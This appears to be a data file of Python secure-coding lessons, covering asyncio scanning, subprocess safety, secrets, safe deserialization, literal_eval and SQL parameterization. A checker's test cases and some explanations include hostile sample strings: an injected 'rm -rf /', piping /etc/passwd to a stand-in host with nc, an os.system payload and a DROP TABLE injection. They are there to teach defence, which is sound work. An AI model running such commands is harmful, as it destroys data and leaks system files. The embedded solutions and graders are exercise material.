    story: `The functional stdlib turns loops into tight, readable transforms — and scales your thinking to big data.`,
    deepDive: `<code>itertools</code> and <code>functools</code> give you grouping, batching, and reduction without hand-rolled loops:
<pre>import itertools, functools
# group sorted data by a key
for key, grp in itertools.groupby(rows, key=lambda r: r["user"]): ...
functools.reduce(lambda a, b: a + b, nums)     # fold a sequence
functools.lru_cache(maxsize=None)              # memoise expensive calls
itertools.islice(stream, 100)                  # take N from a huge/endless source</pre>
<p><b>Scaling note:</b> for I/O-bound work at volume (thousands of hosts/APIs) the right tool is <code>asyncio</code> — cooperative concurrency on one thread, and it genuinely runs here (see the next two lessons). <code>concurrent.futures.ThreadPoolExecutor</code> needs OS threads (great locally, but a browser WASM sandbox can't spawn them); <code>multiprocessing</code> is for CPU-bound work. Match the tool to the bottleneck.</p>`,
    why: `"Now do it for a million rows" tests whether you stream (itertools/generators) instead of loading everything, and whether you know the concurrency options for I/O-bound scale.`,
    keyPoints: [
      "groupby needs the data sorted by the same key first.",
      "reduce folds a sequence; lru_cache memoises; islice bounds a stream.",
      "I/O-bound scale: asyncio (runs here). Threads need the OS; multiprocessing is for CPU-bound.",
    ],
    references: [
      { title: "Python docs — itertools", url: "https://docs.python.org/3/library/itertools.html" },
      { title: "Python docs — functools", url: "https://docs.python.org/3/library/functools.html" },
      { title: "Python docs — argparse", url: "https://docs.python.org/3/library/argparse.html" },
      { title: "Python docs — logging HOWTO", url: "https://docs.python.org/3/howto/logging.html" },
      { title: "Python docs — asyncio", url: "https://docs.python.org/3/library/asyncio.html" },
    ],
    concept: `<pre>logins.sort(key=lambda t: t[0])
for user, grp in itertools.groupby(logins, key=lambda t: t[0]):
    ...  # grp is this user's rows</pre>`,
    task: `Given <code>logins</code> (list of <code>(user, ok)</code> tuples), use <code>itertools.groupby</code> to build <code>fails_by_user</code> = a dict of user → count of their <b>failed</b> logins (where <code>ok</code> is False).`,
    starter: `import itertools\nlogins = [("alice", True), ("bob", False), ("alice", False), ("bob", False), ("alice", False)]\n\n# fails_by_user = ?  (remember: sort by the key before groupby)\n`,
    check: `
if 'fails_by_user' not in globals():
    _feedback = "Create fails_by_user."
elif fails_by_user == {"alice": 2, "bob": 2}:
    _passed = True; _feedback = "Grouped and tallied with itertools — scales far better than nested loops. 🧮"
else:
    _feedback = f"Expected {{'alice': 2, 'bob': 2}}. Got {globals().get('fails_by_user')!r}. Did you sort by user before groupby?"
`,
    hints: ["groupby only groups ADJACENT equal keys — sort logins by user first.", "For each (user, group), count rows where ok is False.", "Build the dict: fails_by_user[user] = sum(1 for _, ok in group if not ok)."],
    solution: `import itertools\nlogins = [("alice", True), ("bob", False), ("alice", False), ("bob", False), ("alice", False)]\n\nlogins.sort(key=lambda t: t[0])\nfails_by_user = {}\nfor user, group in itertools.groupby(logins, key=lambda t: t[0]):\n    fails_by_user[user] = sum(1 for _, ok in group if not ok)\nprint(fails_by_user)`,
  },
  {
    id: "q5", world: "w22", title: "Read the Traceback (and run locally)", xp: 100,
    story: `In an interview you'll be handed a crashing script. The traceback already tells you where and why — if you can read it.`,
    deepDive: `Read a traceback <b>bottom-up</b>: the last line is the exception type and message; the frames above are the call stack, most-recent last. The last <code>File</code> frame inside <i>your</i> code is usually the culprit.
<pre>Traceback (most recent call last):
  File "scan.py", line 42, in &lt;module&gt;
    main()
  File "scan.py", line 31, in main
    host = record["hostname"]
KeyError: 'hostname'          &lt;- type: KeyError, at scan.py line 31</pre>
<p><b>Run it for real (outside this sandbox):</b> <code>python -m venv .venv</code> → activate it → <code>pip install requests</code> → <code>python scan.py</code>. When it throws, you'll read exactly this traceback.</p>
<p><b>🖥️ Hands-on real-OS labs — step by step.</b> OS threads, multiprocessing, subprocess and raw sockets can't run in any browser, so do them in a free cloud Linux terminal (no setup):</p>
<ol>
<li>Open <a href="https://codespaces.new/teamshieldops-maker/python" target="_blank" rel="noopener noreferrer">codespaces.new/teamshieldops-maker/python</a> — or on GitHub, the green <b>Code</b> button → <b>Codespaces</b> tab → <b>Create codespace on main</b>.</li>
<li>Wait ~1–2 min while it builds. The devcontainer auto-installs <code>scapy</code>, <code>cryptography</code>, <code>requests</code> and <code>pytest</code> for you.</li>
<li>In the terminal at the bottom, run: <code>cd labs &amp;&amp; python check.py</code> — you'll see four <b>⏳ TODO</b> labs. <i>You</i> write the code.</li>
<li>Open a lab file (start with <code>labs/lab1_threads.py</code>), read the <b>YOUR TASK</b> block at the top, and fill in the function marked <code>TODO</code> / <code>raise NotImplementedError</code>.</li>
<li>Re-run <code>python check.py</code> (or <code>pytest -q</code>) until it prints <b>✅ complete</b>. Work through <code>lab1</code>→<code>lab4</code> until it reports <b>4/4 labs complete</b>.</li>
<li>Stuck on one? The worked answer is in <code>labs/solutions/</code> — read it, understand it, then type it yourself. Finished early? Try the extensions in <code>labs/TASKS.md</code>.</li>
<li>Want the network labs too? <code>cd ../net-labs &amp;&amp; python check.py</code> — a port scanner, a scapy packet crafter, and a framed TCP protocol, same practice flow.</li>
</ol>
<p><b>No Codespaces?</b> Same thing on any machine with Python 3.11+: <code>git clone https://github.com/teamshieldops-maker/python</code> → <code>pip install -r requirements.txt</code> → <code>cd labs &amp;&amp; python check.py</code>.</p>`,
    why: `"Walk me through this error" is a staple. Reading a traceback fast — exception at the bottom, culprit in the last in-code frame — is a daily skill and an instant credibility signal.`,
    keyPoints: [
      "Last line = exception type + message. Read tracebacks bottom-up.",
      "The last 'File ... line N' frame in your code is usually the fault.",
      "Locally: venv → pip install → python script.py → read the traceback it prints.",
    ],
    references: [
      { title: "Python docs — venv", url: "https://docs.python.org/3/library/venv.html" },
      { title: "Python docs — argparse", url: "https://docs.python.org/3/library/argparse.html" },
      { title: "Python docs — logging HOWTO", url: "https://docs.python.org/3/howto/logging.html" },
      { title: "Python docs — asyncio", url: "https://docs.python.org/3/library/asyncio.html" },
    ],
    concept: `The last line is <code>ErrorType: message</code>; each <code>File "...", line N, in func</code> is a stack frame. The deepest frame in your own code is where to look first.`,
    task: `A crashing run's traceback is given as the string <code>tb</code>. Set <code>error_type</code> to the exception type on its last line, and <code>culprit_line</code> to the line number from the <b>last</b> <code>File</code> frame.`,
    starter: `tb = """Traceback (most recent call last):\n  File "scan.py", line 42, in <module>\n    main()\n  File "scan.py", line 31, in main\n    host = record["hostname"]\nKeyError: 'hostname'"""\n\n# error_type = ? ; culprit_line = ?\n`,
    check: `
if 'error_type' not in globals() or 'culprit_line' not in globals():
    _feedback = "Create error_type and culprit_line."
elif error_type == "KeyError" and culprit_line == 31:
    _passed = True; _feedback = "Read it bottom-up: KeyError at scan.py line 31. That's the debugging instinct. 🔎"
else:
    _feedback = f"Expected error_type 'KeyError' and culprit_line 31. Got {globals().get('error_type')!r}, {globals().get('culprit_line')!r}."
`,
    hints: ["Split tb into lines; the last line is 'ErrorType: message' — split on the first ':'.", "The 'File' lines are frames; take the LAST one.", "From a File line, the number sits between 'line ' and the next ','."],
    solution: `tb = """Traceback (most recent call last):\n  File "scan.py", line 42, in <module>\n    main()\n  File "scan.py", line 31, in main\n    host = record["hostname"]\nKeyError: 'hostname'"""\n\nlines = [l.strip() for l in tb.strip().splitlines() if l.strip()]\nerror_type = lines[-1].split(":", 1)[0].strip()\nfile_frames = [l for l in lines if l.startswith("File")]\nculprit_line = int(file_frames[-1].split("line ")[1].split(",")[0])\nprint(error_type, culprit_line)`,
  },
  {
    id: "q7", world: "w22", title: "Concurrency with asyncio", xp: 130,
    story: `Scanning 500 hosts one-at-a-time is painfully slow. Because the work is I/O-bound (waiting on the network), <code>asyncio</code> lets you wait on all of them at once — on a single thread.`,
    deepDive: `An <code>async def</code> is a coroutine; <code>await</code> yields control while it waits, so other coroutines run meanwhile. <code>asyncio.gather</code> launches many at once and collects results in order:
<pre>async def probe(host):
    await asyncio.sleep(0.1)          # a network round-trip
    return f"{host}:open"

results = await asyncio.gather(*[probe(h) for h in hosts])</pre>
<p>This is <b>real concurrency</b>: 500 probes that each wait 0.1s finish in ~0.1s, not 50s — the waits overlap. (Threads would also work locally, but asyncio is the modern default for I/O-bound security tooling, and it runs right here in the browser.)</p>
<p>Want to run <b>real OS threads and multiprocessing</b> yourself? Follow the step-by-step Codespaces labs in the <b>"Read the Traceback (and run locally)"</b> lesson of this world — <code>lab1_threads.py</code> and <code>lab2_multiprocessing.py</code> are waiting for you.</p>`,
    why: `"How would you speed up a scanner hitting thousands of endpoints?" The strong answer is asyncio for I/O-bound work (overlap the waits), threads/processes only where they fit. Saying <i>why</i> asyncio shows real depth.`,
    keyPoints: [
      "async def + await; await yields so other coroutines run.",
      "asyncio.gather(*coros) runs them concurrently, results in order.",
      "Overlapping I/O waits is the whole win for scanners and API clients.",
    ],
    references: [
      { title: "Python docs — asyncio", url: "https://docs.python.org/3/library/asyncio-task.html" },
      { title: "Python docs — argparse", url: "https://docs.python.org/3/library/argparse.html" },
      { title: "Python docs — logging HOWTO", url: "https://docs.python.org/3/howto/logging.html" },
      { title: "Python docs — asyncio", url: "https://docs.python.org/3/library/asyncio.html" },
    ],
    concept: `<pre>results = await asyncio.gather(*[probe(h) for h in hosts])</pre>`,
    task: `A coroutine <code>probe(host)</code> is provided (it awaits ~0.1s then returns <code>"{host}:open"</code>). Write <code>async def scan_all(hosts)</code> that probes <b>all</b> hosts concurrently and returns a dict <code>{host: result}</code>.`,
    starter: `import asyncio\n\nasync def probe(host):\n    await asyncio.sleep(0.1)   # simulates a network round-trip\n    return f"{host}:open"\n\n# async def scan_all(hosts): ...  run every probe concurrently, return {host: result}\n`,
    check: `
import asyncio, time
if 'scan_all' not in globals():
    _feedback = "Define async def scan_all(hosts)."
else:
    _hosts = ["h1", "h2", "h3", "h4", "h5", "h6"]
    _t = time.time()
    _r = await scan_all(_hosts)
    _el = time.time() - _t
    if not (isinstance(_r, dict) and len(_r) == 6 and _r.get("h1") == "h1:open"):
        _feedback = "scan_all should return {host: result} for every host."
    elif _el >= 0.3:
        _feedback = f"Correct results, but it took {_el:.2f}s — that's SEQUENTIAL. Use asyncio.gather so the 6 probes overlap."
    else:
        _passed = True; _feedback = f"⚡ Concurrent — 6 probes (0.1s each) finished in {_el:.2f}s, not 0.6s. asyncio.gather overlapped the I/O."
`,
    hints: ["Build a list of coroutines: [probe(h) for h in hosts].", "await asyncio.gather(*that_list) runs them at once and returns results in order.", "zip the hosts with the results into a dict."],
    solution: `import asyncio\n\nasync def probe(host):\n    await asyncio.sleep(0.1)\n    return f"{host}:open"\n\nasync def scan_all(hosts):\n    results = await asyncio.gather(*[probe(h) for h in hosts])\n    return dict(zip(hosts, results))`,
  },
  {
    id: "q8", world: "w22", title: "Bounded Concurrency (Semaphore)", xp: 150,
    story: `Firing 10,000 requests at once will get you rate-limited or will melt the target. Real scanners cap how many run at the same time.`,
    deepDive: `An <code>asyncio.Semaphore(limit)</code> lets only <code>limit</code> coroutines into the critical section at once; the rest wait their turn:
<pre>sem = asyncio.Semaphore(limit)
async def guarded(h):
    async with sem:          # at most 'limit' inside here at a time
        return await probe(h)
results = await asyncio.gather(*[guarded(h) for h in hosts])</pre>
<p>With 6 tasks and a limit of 2, you get 3 waves — faster than sequential, but never more than 2 connections open. This is the pattern that keeps automation a good citizen.</p>`,
    why: `"How do you stop your scanner from overwhelming the target or tripping rate limits?" Bounded concurrency with a semaphore is the expected, production-grade answer.`,
    keyPoints: [
      "Unbounded gather can open thousands of connections at once — bad.",
      "asyncio.Semaphore(limit) + 'async with sem' caps simultaneous work.",
      "Still concurrent (waves), just capped — faster than sequential, safe for the target.",
    ],
    references: [
      { title: "Python docs — asyncio.Semaphore", url: "https://docs.python.org/3/library/asyncio-sync.html#asyncio.Semaphore" },
      { title: "Python docs — argparse", url: "https://docs.python.org/3/library/argparse.html" },
      { title: "Python docs — logging HOWTO", url: "https://docs.python.org/3/howto/logging.html" },
      { title: "Python docs — asyncio", url: "https://docs.python.org/3/library/asyncio.html" },
    ],
    concept: `<pre>sem = asyncio.Semaphore(limit)
async def guarded(h):
    async with sem:
        return await probe(h)</pre>`,
    task: `A coroutine <code>probe(host)</code> (~0.1s) is provided. Write <code>async def scan_bounded(hosts, limit)</code> that probes all hosts concurrently but with <b>at most <code>limit</code></b> running at once (use <code>asyncio.Semaphore</code>), returning a dict <code>{host: result}</code>.`,
    starter: `import asyncio\n\nasync def probe(host):\n    await asyncio.sleep(0.1)\n    return f"{host}:open"\n\n# async def scan_bounded(hosts, limit): ...  at most 'limit' probes at a time\n`,
    check: `
import asyncio, time
if 'scan_bounded' not in globals():
    _feedback = "Define async def scan_bounded(hosts, limit)."
else:
    _hosts = ["h%d" % i for i in range(6)]
    _t = time.time()
    _r = await scan_bounded(_hosts, 2)
    _el = time.time() - _t
    if not (isinstance(_r, dict) and len(_r) == 6 and _r.get("h0") == "h0:open"):
        _feedback = "scan_bounded should return {host: result} for all 6 hosts."
    elif _el < 0.22:
        _feedback = f"Finished in {_el:.2f}s — that's ALL at once (no cap). Gate each probe with 'async with asyncio.Semaphore(limit)'."
    elif _el >= 0.55:
        _feedback = f"Took {_el:.2f}s — that's sequential. gather the guarded coroutines so 'limit' run in parallel."
    else:
        _passed = True; _feedback = f"🏆 Bounded concurrency: 6 probes, 2 at a time, ~{_el:.2f}s. The semaphore pattern that keeps you from opening 10k connections at once."
`,
    hints: ["Create sem = asyncio.Semaphore(limit).", "Wrap each probe: 'async with sem: return await probe(h)'.", "gather the guarded coroutines, then zip into a dict."],
    solution: `import asyncio\n\nasync def probe(host):\n    await asyncio.sleep(0.1)\n    return f"{host}:open"\n\nasync def scan_bounded(hosts, limit):\n    sem = asyncio.Semaphore(limit)\n    async def guarded(h):\n        async with sem:\n            return await probe(h)\n    results = await asyncio.gather(*[guarded(h) for h in hosts])\n    return dict(zip(hosts, results))`,
  },
  {
    id: "q9", world: "w22", title: "Real-OS: Threads, Processes & Sockets 🖥", xp: 150,
    story: `Some things a browser literally cannot do — spawn OS threads, fork processes, run a subprocess, or open a raw socket. That's exactly what the hands-on <b>Codespaces labs</b> are for. Here's the pattern for each so the lab isn't a cold start.`,
    deepDive: `Pyodide (browser Python) has <b>no OS process model</b> — it can't spawn threads, fork processes, run a subprocess, or open a raw socket. That's exactly what the <b>labs/</b> Codespaces labs cover. The four patterns you'll implement, and when to reach for each:
<pre># 1) THREADS — overlap blocking I/O (network/disk); the GIL is released during I/O
from concurrent.futures import ThreadPoolExecutor
with ThreadPoolExecutor(max_workers=16) as pool:
    results = list(pool.map(probe, hosts))   # 1000 slow calls ≈ one call's time

# 2) PROCESSES — real CPU parallelism (each process has its OWN GIL + core)
from multiprocessing import Pool
with Pool() as pool:
    hits = pool.map(crack_one, candidates)   # uses every core

# 3) SUBPROCESS — run a real program SAFELY
import subprocess
subprocess.run(["ping", "-c", "1", host])        # list form => metacharacters inert
# subprocess.run(f"ping {host}", shell=True)     # injectable command string!

# 4) SOCKETS — the raw network primitive behind every scanner/server
import socket
with socket.create_connection((host, 80), timeout=1) as s:
    s.sendall(b"GET / HTTP/1.0\\r\\n\\r\\n"); print(s.recv(1024))</pre>
<p><b>Choosing the tool:</b> I/O-bound work (waiting on network/disk) → <b>threads</b> or asyncio; CPU-bound work (hashing, number-crunching) → <b>processes</b> (threads can't help — the GIL serialises them). <b>Pitfalls the lab makes you feel:</b> using threads for CPU work (zero speedup), forgetting to bound concurrency (socket/file-descriptor exhaustion), and building a shell string instead of an argument list (command injection).</p>
<p><b>What you'll build (labs/):</b> lab1 a threaded host-prober, lab2 a multiprocessing hash-cracker, lab3 safe-vs-unsafe subprocess, lab4 a TCP echo client/server. <b>How to start:</b> header <b>🧪 Labs</b> button → one-click Codespace → <code>pip install -r requirements.txt</code> → <code>cd labs &amp;&amp; python check.py</code>, then fill each TODO until it reports ✅.</p>
<p>You can't run threads/sockets in this browser tab — but you <b>can</b> nail the security rule from lab 3 right here 👇</p>`,
    why: `"Speed up 1,000 slow API calls?" → threads. "A CPU-bound hash crack?" → processes. "Shell out without command injection?" → an argument list with shell=False. These are classic interview splits, and the labs make you write each one.`,
    keyPoints: [
      "Threads = I/O-bound concurrency; multiprocessing = CPU-bound parallelism (GIL).",
      "subprocess with a LIST + shell=False keeps shell metacharacters inert.",
      "Sockets are the primitive behind scanners/servers — build them in the Codespaces labs.",
    ],
    references: [
      { title: "Python docs — concurrent.futures", url: "https://docs.python.org/3/library/concurrent.futures.html" },
      { title: "Python docs — argparse", url: "https://docs.python.org/3/library/argparse.html" },
      { title: "Python docs — logging HOWTO", url: "https://docs.python.org/3/howto/logging.html" },
      { title: "Python docs — asyncio", url: "https://docs.python.org/3/library/asyncio.html" },
    ],
    concept: `A subprocess argument LIST is safe; a shell string with metacharacters is injectable — encode that rule.`,
    task: `This is lab 3's security rule, and it runs right here. Implement <code>will_inject(cmd)</code>: return <b>False</b> when <code>cmd</code> is a <b>list</b> (the safe argument-vector form), and for a <b>string</b> return <b>True</b> only if it contains a shell metacharacter — any of <code>;</code> <code>|</code> <code>&amp;</code> <code>$(</code> <code>&gt;</code> <code>&lt;</code> — else False. (That's exactly why <code>subprocess.run([...])</code> is safe and <code>run(f"...", shell=True)</code> is not.)`,
    starter: `def will_inject(cmd):\n    # list form (argument vector) is always safe -> False\n    # a shell string with a metacharacter (; | & $( > <) is injectable -> True\n    ...\n`,
    check: `
try:
    _cases = [
        ("ping -c1 x; rm -rf /", True),
        (["ping", "-c1", "x; rm -rf /"], False),
        ("ping -c1 8.8.8.8", False),
        ("cat /etc/passwd | nc evil 1234", True),
        (["echo", "hello"], False),
    ]
    _ok = all(will_inject(c) is exp for c, exp in _cases)
    if _ok:
        _passed = True; _feedback = "✅ You encoded it: a list is always safe, a shell string with metacharacters is injectable. Now spawn real threads/processes/sockets in the Codespace — cd labs && python check.py"
    else:
        _bad = [(c, will_inject(c), exp) for c, exp in _cases if will_inject(c) is not exp]
        _feedback = f"Not yet. A list must be False; a string with ; | & $( > < must be True; a clean string False. Failing: {_bad}"
except NameError:
    _feedback = "Define will_inject(cmd)."
`,
    hints: ["First: if isinstance(cmd, list): return False (the safe argument-vector form).", "Otherwise return any(ch in cmd for ch in [';','|','&','$(','>','<']).", "This is the exact difference between subprocess.run([...]) and run(f'...', shell=True)."],
    solution: `def will_inject(cmd):\n    if isinstance(cmd, list):\n        return False\n    metachars = [";", "|", "&", "$(", ">", "<"]\n    return any(ch in cmd for ch in metachars)\n\nprint(will_inject("ping -c1 x; rm -rf /"), will_inject(["ping", "-c1", "x; rm -rf /"]))`,
  },
  {
    id: "q6", world: "w22", title: "Capstone: a CLI Audit Tool", xp: 200,
    story: `No hints. Combine everything from this tier into one runnable tool — argparse, csv, ipaddress, dates and logging.`,
    deepDive: `This is a realistic take-home: a clear brief, a blank editor, and a definition of done. Decompose it — parse args, parse data, apply the rule, log findings, summarise.`,
    why: `Tying argparse + parsing + security logic + logging into one correct tool is precisely the "can you actually build it?" bar.`,
    keyPoints: [
      "Decompose: args -> parse data -> filter by rule -> log -> summarise.",
      "Reuse the right stdlib for each step.",
      "Emit a clear summary, and log the findings.",
    ],
    references: [
      { title: "Python docs — argparse", url: "https://docs.python.org/3/library/argparse.html" },
      { title: "Python docs — logging HOWTO", url: "https://docs.python.org/3/howto/logging.html" },
      { title: "Python docs — asyncio", url: "https://docs.python.org/3/library/asyncio.html" },
    ],
    concept: `You have <code>argv</code>, <code>SAMPLE_CSV</code>, and <code>today</code>. Build a tool that flags risky hosts and reports how many.`,
    task: `Parse <code>argv</code> for <code>--cidr</code> (default <code>"10.0.9.0/24"</code>) and <code>--max-age</code> (int, default 60). From <code>SAMPLE_CSV</code>, a host is flagged if its IP is in <code>--cidr</code> AND (non-compliant OR <code>last_seen</code> is more than <code>--max-age</code> days before <code>today</code>). Set <code>flagged</code> = sorted flagged names and <code>summary</code> = <code>f"FLAGGED {n} host(s)"</code>.`,
    starter: `import argparse, csv, io, ipaddress\nfrom datetime import date, datetime\ntoday = date(2026, 11, 13)\nargv = ["--cidr", "10.0.9.0/24", "--max-age", "60"]\n\n# Build flagged and summary from scratch.\n`,
    check: `
if 'flagged' not in globals() or 'summary' not in globals():
    _feedback = "Create flagged and summary."
elif list(flagged) == ["KIOSK-03", "SERVER-09"] and summary == "FLAGGED 2 host(s)":
    _passed = True; _feedback = "🏆 Capstone cleared — a parameterised CLI audit tool, end to end. That's job-ready."
else:
    _feedback = f"Expected flagged ['KIOSK-03', 'SERVER-09'] and summary 'FLAGGED 2 host(s)'. Got flagged={list(globals().get('flagged', []))}, summary={globals().get('summary')!r}."
`,
    hints: [],
    solution: `import argparse, csv, io, ipaddress\nfrom datetime import date, datetime\ntoday = date(2026, 11, 13)\nargv = ["--cidr", "10.0.9.0/24", "--max-age", "60"]\n\nparser = argparse.ArgumentParser()\nparser.add_argument("--cidr", default="10.0.9.0/24")\nparser.add_argument("--max-age", type=int, default=60)\nns = parser.parse_args(argv)\n\nnet = ipaddress.ip_network(ns.cidr)\nflagged = []\nfor r in csv.DictReader(io.StringIO(SAMPLE_CSV)):\n    if ipaddress.ip_address(r["ip"]) in net:\n        seen = datetime.strptime(r["last_seen"], "%Y-%m-%d").date()\n        stale = (today - seen).days > ns.max_age\n        if r["compliant"] == "false" or stale:\n            flagged.append(r["name"])\nflagged = sorted(flagged)\nsummary = f"FLAGGED {len(flagged)} host(s)"\nprint(summary, flagged)`,
  },

  /* ================= WORLD 23: SECURE PYTHON CODING ================= */
  {
    id: "s1", world: "w23", title: "Secure Tokens (secrets)", xp: 110,
    story: `Session IDs, API keys and reset tokens must be unguessable. <code>random</code> is predictable; <code>secrets</code> is built for this.`,
    deepDive: `<code>random</code> is a deterministic PRNG — seeded, reproducible, and <b>predictable</b> to an attacker who sees a few outputs. For anything security-sensitive use the <code>secrets</code> module:
<pre>import secrets
secrets.token_hex(16)        # 32-hex-char token
secrets.token_urlsafe(16)    # URL-safe token
secrets.compare_digest(a, b) # constant-time equality</pre>
<p>Compare secrets with <code>compare_digest</code>, never <code>==</code> — <code>==</code> returns early on the first differing byte, leaking length/content via timing.</p>
<p><b>Passwords are different again:</b> never store them raw or as a fast hash. Use a slow, salted KDF — <code>bcrypt</code>, <code>argon2</code>, or <code>PBKDF2</code> with a per-user salt and many iterations. You'll run real PBKDF2 a few lessons from now ("Password Hashing").</p>`,
    why: `"How do you generate a session token / compare a signature?" The expected answer is the secrets module and constant-time comparison. Reaching for random here is an instant red flag.`,
    keyPoints: [
      "secrets (not random) for tokens, keys, reset codes.",
      "compare_digest for constant-time equality — never == on secrets.",
      "Passwords: slow salted KDF (bcrypt/argon2/pbkdf2), never plain or SHA-only.",
    ],
    references: [
      { title: "Python docs — secrets", url: "https://docs.python.org/3/library/secrets.html" },
      { title: "OWASP Top 10", url: "https://owasp.org/www-project-top-ten/" },
      { title: "Bandit — Python security linter", url: "https://bandit.readthedocs.io/" },
      { title: "PortSwigger Web Security Academy", url: "https://portswigger.net/web-security" },
    ],
    concept: `<pre>token = secrets.token_hex(16)
ok = secrets.compare_digest(given, expected)</pre>`,
    task: `Set <code>token</code> to a fresh 16-byte hex token from <code>secrets</code> (32 hex chars), and <code>is_valid</code> to a <b>constant-time</b> comparison of <code>given</code> against <code>expected</code>.`,
    starter: `import secrets\ngiven = "abc123"\nexpected = "abc123"\n\n# token = ? ; is_valid = ?\n`,
    check: `
if 'token' not in globals() or 'is_valid' not in globals():
    _feedback = "Create token and is_valid."
elif isinstance(token, str) and len(token) == 32 and all(c in "0123456789abcdef" for c in token) and is_valid is True:
    _passed = True; _feedback = "🔐 Unpredictable token via secrets, compared in constant time. That resists guessing AND timing attacks."
else:
    _feedback = f"Expected a 32-char hex token and is_valid True. Got token={globals().get('token')!r}."
`,
    hints: ["secrets.token_hex(16) gives 32 hex characters.", "secrets.compare_digest(given, expected) is the constant-time compare.", "Avoid random and avoid == for the comparison."],
    solution: `import secrets\ngiven = "abc123"\nexpected = "abc123"\n\ntoken = secrets.token_hex(16)\nis_valid = secrets.compare_digest(given, expected)\nprint(token, is_valid)`,
  },
  {
    id: "s2", world: "w23", title: "Safe Deserialization", xp: 110,
    story: `Turning bytes from an untrusted source back into objects is where a lot of RCE lives. Choose a data-only format.`,
    deepDive: `<code>pickle</code>, <code>marshal</code> and <code>yaml.load</code> can <b>execute arbitrary code</b> while "loading" attacker-controlled data — that's remote code execution, not parsing. For untrusted input use a data-only format:
<pre>import json
data = json.loads(raw)        # safe: only data comes back
# NEVER: pickle.loads(untrusted)   -> can run code
# YAML:  yaml.safe_load(raw)        -> not yaml.load(raw)</pre>
<p>Rule of thumb: if the loader can reconstruct arbitrary Python objects, it can be weaponised. Keep untrusted data in JSON (or validate a schema).</p>`,
    why: `"Any risk in pickling data from users?" — yes, deserialization RCE. Knowing json/yaml.safe_load vs pickle/yaml.load is a classic secure-coding checkpoint.`,
    keyPoints: [
      "pickle.loads / yaml.load on untrusted data = code execution.",
      "Use json for untrusted data; yaml.safe_load if you must use YAML.",
      "Deserialization should return data, never run code.",
    ],
    references: [
      { title: "Python docs — pickle (security warning)", url: "https://docs.python.org/3/library/pickle.html" },
      { title: "OWASP Top 10", url: "https://owasp.org/www-project-top-ten/" },
      { title: "Bandit — Python security linter", url: "https://bandit.readthedocs.io/" },
      { title: "PortSwigger Web Security Academy", url: "https://portswigger.net/web-security" },
    ],
    concept: `<pre>data = json.loads(raw)   # safe, data-only
# pickle.loads(raw)       # unsafe on untrusted input</pre>`,
    task: `<code>raw</code> is a JSON string from an untrusted client. Deserialize it <b>safely</b> into a dict called <code>data</code> (the right tool here is json, not pickle).`,
    starter: `raw = '{"user": "alice", "role": "admin"}'\n\n# data = safely parsed dict\n`,
    check: `
if 'data' not in globals():
    _feedback = "Create data."
elif data == {"user": "alice", "role": "admin"}:
    _passed = True; _feedback = "✅ json returns data only — no code path for an attacker. (pickle here would be an RCE waiting to happen.)"
else:
    _feedback = f"Expected the parsed dict. Got {globals().get('data')!r}."
`,
    hints: ["json.loads(raw) turns the string into a dict.", "Do not use pickle/eval on untrusted input.", "The result should equal the JSON object."],
    solution: `import json\nraw = '{"user": "alice", "role": "admin"}'\n\ndata = json.loads(raw)\nprint(data)`,
  },
  {
    id: "s3", world: "w23", title: "literal_eval, not eval", xp: 120,
    story: `Sometimes you must parse a Python-ish literal from text. <code>eval</code> will run anything; <code>ast.literal_eval</code> only reads data.`,
    deepDive: `<code>eval(s)</code> / <code>exec(s)</code> on untrusted <code>s</code> is arbitrary code execution. When you genuinely need to parse a literal (list, dict, number, string, tuple, bool, None), use <code>ast.literal_eval</code>, which parses ONLY those and raises on anything else:
<pre>import ast
ast.literal_eval("[1, 2, {'ok': True}]")   # -> the list
ast.literal_eval("__import__('os').system('rm -rf /')")  # -> raises, never runs</pre>`,
    why: `If you ever see eval() on input in a review, that's a finding. Showing ast.literal_eval as the safe alternative is exactly the instinct interviewers check.`,
    keyPoints: [
      "eval/exec on untrusted input = RCE.",
      "ast.literal_eval parses only literals and raises on code.",
      "If you don't need even literals, prefer json.",
    ],
    references: [
      { title: "Python docs — ast.literal_eval", url: "https://docs.python.org/3/library/ast.html#ast.literal_eval" },
      { title: "OWASP Top 10", url: "https://owasp.org/www-project-top-ten/" },
      { title: "Bandit — Python security linter", url: "https://bandit.readthedocs.io/" },
      { title: "PortSwigger Web Security Academy", url: "https://portswigger.net/web-security" },
    ],
    concept: `<pre>parsed = ast.literal_eval("[1, 2, 3]")   # safe
# eval("[1,2,3]")  works too, but also runs any code -> never on untrusted input</pre>`,
    task: `Parse <code>raw</code> (a literal) into <code>parsed</code> with <code>ast.literal_eval</code>. Then confirm the dangerous string <code>evil</code> is <b>rejected</b>: set <code>evil_blocked</code> True if parsing it raises.`,
    starter: `import ast\nraw = "[1, 2, {'ok': True}]"\nevil = "__import__('os').getcwd()"\n\n# parsed = ? ; evil_blocked = ?\n`,
    check: `
if 'parsed' not in globals() or 'evil_blocked' not in globals():
    _feedback = "Create parsed and evil_blocked."
elif parsed == [1, 2, {"ok": True}] and evil_blocked is True:
    _passed = True; _feedback = "🧱 literal_eval read the data and refused the code. That's the safe parser."
else:
    _feedback = f"Expected parsed [1, 2, {{'ok': True}}] and evil_blocked True. Got parsed={globals().get('parsed')!r}, evil_blocked={globals().get('evil_blocked')!r}."
`,
    hints: ["parsed = ast.literal_eval(raw).", "Wrap ast.literal_eval(evil) in try/except; set evil_blocked True in the except.", "Never use eval() here — that would actually run evil."],
    solution: `import ast\nraw = "[1, 2, {'ok': True}]"\nevil = "__import__('os').getcwd()"\n\nparsed = ast.literal_eval(raw)\ntry:\n    ast.literal_eval(evil)\n    evil_blocked = False\nexcept Exception:\n    evil_blocked = True\nprint(parsed, evil_blocked)`,
  },
  {
    id: "s4", world: "w23", title: "Parameterize Your SQL", xp: 120,
    story: `String-building SQL is how injection happens. Keep the query and the data strictly separate.`,
    deepDive: `Never interpolate user input into SQL: <code>f"... WHERE name = '{name}'"</code> lets <code>name</code> change the query's meaning. Use <b>parameter placeholders</b> so the driver sends data separately and the DB never parses it as SQL:
<pre>cur.execute("SELECT * FROM users WHERE name = ?", (name,))   # sqlite
cur.execute("... WHERE name = %s", (name,))                  # psycopg
</pre>
<p>The value <code>x'; DROP TABLE users;--</code> stays a harmless string. ORMs parameterize for you — the anti-pattern is manual string formatting.</p>`,
    why: `SQL injection is still everywhere. "How do you prevent it?" → parameterized queries (not escaping by hand, not f-strings). This is table-stakes secure coding.`,
    keyPoints: [
      "Placeholders (?, %s) keep data out of the SQL text.",
      "Never f-string/format user input into a query.",
      "ORMs/query builders parameterize under the hood.",
    ],
    references: [
      { title: "Python docs — sqlite3 placeholders", url: "https://docs.python.org/3/library/sqlite3.html#how-to-use-placeholders-to-bind-values-in-sql-queries" },
